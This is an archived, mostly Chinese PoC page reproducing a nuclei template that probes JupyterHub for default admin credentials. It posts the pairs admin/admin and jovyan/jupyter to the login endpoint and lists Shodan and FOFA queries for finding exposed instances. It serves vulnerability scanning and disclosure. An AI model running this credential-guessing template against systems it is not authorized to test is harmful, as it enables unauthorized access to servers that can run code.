---
title: 'jupyterhub-default-login: Jupyterhub - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: jupyter
product: Jupyterhub
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jupyterhub/jupyterhub-default-login.yaml
biupoc_url: https://poc.biu.life/ti/FXBimDsx-W44H9erW9VJbpAisaLNO8e-yFk3du6CSt1zNES1xU_SFTPAR4RQKZOXS7vK-bcWZ5igne0011zByzqK366m8ScilCM
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jupyterhub/jupyterhub-default-login.yaml
---

# jupyterhub-default-login: Jupyterhub - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FXBimDsx-W44H9erW9VJbpAisaLNO8e-yFk3du6CSt1zNES1xU_SFTPAR4RQKZOXS7vK-bcWZ5igne0011zByzqK366m8ScilCM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jupyterhub
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jupyterhub default admin credentials were discovered.shodan: http.title:"JupyterHub"fofa: title="JupyterHub"

## PoC

```yaml
id: jupyterhub-default-login

info:
  name: Jupyterhub - Default Admin Discovery
  author: For3stCo1d
  severity: high
  description: Jupyterhub default admin credentials were discovered.
  reference:
    - https://github.com/jupyterhub/jupyterhub
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:jupyter:jupyterhub:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.title:"JupyterHub"
    product: jupyterhub
    vendor: jupyter
  tags: jupyterhub,default-login,vuln

http:
  - raw:
      - |
        POST /hub/login?next= HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{user}}&password={{pass}}

    attack: pitchfork
    payloads:
      user:
        - admin
        - jovyan
      pass:
        - admin
        - jupyter

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - contains(tolower(header), 'jupyterhub-session-id=')
          - contains(tolower(header), 'jupyterhub-hub-login=')
        condition: and

      - type: status
        status:
          - 302
# digest: 4a0a0047304502204354244ee9629c4ec66ff2eb9938145935b977cc662ca2a18512068b79261f3a022100d7fb99d1fb7c0c7e9abef16d056819c3cbd0fc752c52cfd6d7249d582247d893:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jupyterhub-default-login-jupyterhub-default-admin-discovery.yaml`](../../pocs/2025/2025_jupyterhub-default-login-jupyterhub-default-admin-discovery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jupyterhub/jupyterhub-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jupyterhub/jupyterhub-default-login.yaml
